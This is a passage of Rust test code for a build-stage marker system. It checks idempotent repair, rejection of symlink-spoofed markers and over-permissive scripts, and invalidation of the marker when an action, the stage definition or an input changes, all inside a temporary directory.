                "if ! {}; then {}; fi; {}",
                check.display(),
                repair.display(),
                verify.display()
            );
            let run_actions = |definition: &str| -> anyhow::Result<std::process::Output> {
                Ok(Command::new("sh")
                    .args(["-eu", "-c", &executable_shell])
                    .env("HOME", temp.path().join("home"))
                    .env("AH_RECIPE_STAGE_NAME", &stage.name)
                    .env("AH_RECIPE_STAGE_DEFINITION_SHA256", definition)
                    .env("AH_PROJECT_BUILD_ROOT", &project_root)
                    .env("AH_RECIPE_STAGE_MARKER_ROOT", &marker_root)
                    .env("AH_TEST_REPAIR_LOG", &repair_log)
                    .env("PATH", &restricted_bin)
                    .reliable_output()?)
            };
            let log_output = |log: &mut File,
                              label: &str,
                              output: &std::process::Output|
             -> anyhow::Result<()> {
                writeln!(log, "{label}.status={}", output.status)?;
                writeln!(
                    log,
                    "{label}.stdout={}",
                    String::from_utf8_lossy(&output.stdout)
                )?;
                writeln!(
                    log,
                    "{label}.stderr={}",
                    String::from_utf8_lossy(&output.stderr)
                )?;
                Ok(())
            };

            let initial_definition = stage_definition_identity(stage);
            let first = run_actions(&initial_definition)?;
            log_output(log, "first", &first)?;
            anyhow::ensure!(first.status.success(), "initial action sequence failed");
            let second = run_actions(&initial_definition)?;
            log_output(log, "second", &second)?;
            anyhow::ensure!(second.status.success(), "idempotent action sequence failed");
            anyhow::ensure!(
                std::fs::read_to_string(&repair_log)?.lines().count() == 1,
                "unchanged stage repaired more than once"
            );

            let marker = marker_root.join(format!("{}.sha256", stage.name));
            let original_marker = std::fs::read(&marker)?;
            let forged_marker = temp.path().join("forged-marker");
            std::fs::write(&forged_marker, &original_marker)?;
            std::fs::remove_file(&marker)?;
            std::os::unix::fs::symlink(&forged_marker, &marker)?;
            let symlinked_marker = Command::new(&verify)
                .env("HOME", temp.path().join("home"))
                .env("AH_RECIPE_STAGE_NAME", &stage.name)
                .env("AH_RECIPE_STAGE_DEFINITION_SHA256", &initial_definition)
                .env("AH_PROJECT_BUILD_ROOT", &project_root)
                .env("AH_RECIPE_STAGE_MARKER_ROOT", &marker_root)
                .env("AH_TEST_REPAIR_LOG", &repair_log)
                .env("PATH", &restricted_bin)
                .reliable_output()?;
            log_output(log, "symlinked_marker", &symlinked_marker)?;
            anyhow::ensure!(
                !symlinked_marker.status.success(),
                "verify accepted a symlink-spoofed marker"
            );
            let repaired_symlink = run_actions(&initial_definition)?;
            log_output(log, "repaired_symlink", &repaired_symlink)?;
            anyhow::ensure!(
                repaired_symlink.status.success()
                    && !marker.symlink_metadata()?.file_type().is_symlink()
                    && std::fs::read_to_string(&repair_log)?.lines().count() == 2,
                "repair did not safely replace the symlink-spoofed marker"
            );

            let mut changed_verify = state_script.clone();
            changed_verify.extend_from_slice(b"\n# action identity changed\n");
            std::fs::write(&verify, changed_verify)?;
            let action_changed = run_actions(&initial_definition)?;
            log_output(log, "action_changed", &action_changed)?;
            anyhow::ensure!(
                action_changed.status.success()
                    && std::fs::read_to_string(&repair_log)?.lines().count() == 3,
                "verify-action content change did not invalidate the marker"
            );

            let mut changed_stage = stage.clone();
            changed_stage
                .env
                .0
                .insert("AH_M68_IDENTITY_PROBE".to_string(), "changed".to_string());
            let changed_definition = stage_definition_identity(&changed_stage);
            let changed = run_actions(&changed_definition)?;
            log_output(log, "definition_changed", &changed)?;
            anyhow::ensure!(
                changed.status.success(),
                "definition change was not repaired"
            );
            anyhow::ensure!(
                std::fs::read_to_string(&repair_log)?.lines().count() == 4,
                "stage-definition change did not invalidate the marker"
            );

            std::fs::write(
                project_root.join(".ah-layer3-dependency-context.json"),
                b"{\"dependency\":2}\n",
            )?;
            let input_changed = run_actions(&changed_definition)?;
            log_output(log, "input_changed", &input_changed)?;
            anyhow::ensure!(
                input_changed.status.success(),
                "input change was not repaired"
            );
            anyhow::ensure!(
                std::fs::read_to_string(&repair_log)?.lines().count() == 5,
                "runtime input change did not invalidate the marker"
            );

            std::fs::set_permissions(&repair, std::fs::Permissions::from_mode(0o777))?;
            let weak_action_permissions = Command::new(&verify)
                .env("HOME", temp.path().join("home"))
                .env("AH_RECIPE_STAGE_NAME", &stage.name)
                .env("AH_RECIPE_STAGE_DEFINITION_SHA256", &changed_definition)
                .env("AH_PROJECT_BUILD_ROOT", &project_root)
                .env("AH_RECIPE_STAGE_MARKER_ROOT", &marker_root)
                .env("AH_TEST_REPAIR_LOG", &repair_log)
                .env("PATH", &restricted_bin)
                .reliable_output()?;
            log_output(log, "weak_action_permissions", &weak_action_permissions)?;
            anyhow::ensure!(
                !weak_action_permissions.status.success(),
                "verify accepted a group/world-writable repair action"
            );
            std::fs::set_permissions(&repair, std::fs::Permissions::from_mode(0o755))?;

            std::fs::remove_file(project_root.join(".ah-layer3-dependencies-primed"))?;
            let failed_verify = Command::new(&verify)
                .env("HOME", temp.path().join("home"))
                .env("AH_RECIPE_STAGE_NAME", &stage.name)
                .env("AH_RECIPE_STAGE_DEFINITION_SHA256", &changed_definition)
                .env("AH_PROJECT_BUILD_ROOT", &project_root)
                .env("AH_RECIPE_STAGE_MARKER_ROOT", &marker_root)
                .env("AH_TEST_REPAIR_LOG", &repair_log)
                .env("PATH", &restricted_bin)
                .reliable_output()?;
            log_output(log, "failed_verify", &failed_verify)?;
            anyhow::ensure!(
                !failed_verify.status.success(),
                "verify accepted a marker after the required stage state disappeared"
            );
            Ok(())
        });
    }

    fn recursive_context_paths(root: &Path) -> anyhow::Result<Vec<PathBuf>> {
        let mut pending = vec![root.to_path_buf()];
        let mut paths = Vec::new();
        while let Some(directory) = pending.pop() {
            for entry in std::fs::read_dir(&directory)? {
                let entry = entry?;
                let path = entry.path();
                paths.push(path.strip_prefix(root)?.to_path_buf());
                if entry.file_type()?.is_dir() {
                    pending.push(path);
                }
            }
        }
        paths.sort();
        Ok(paths)
    }
}
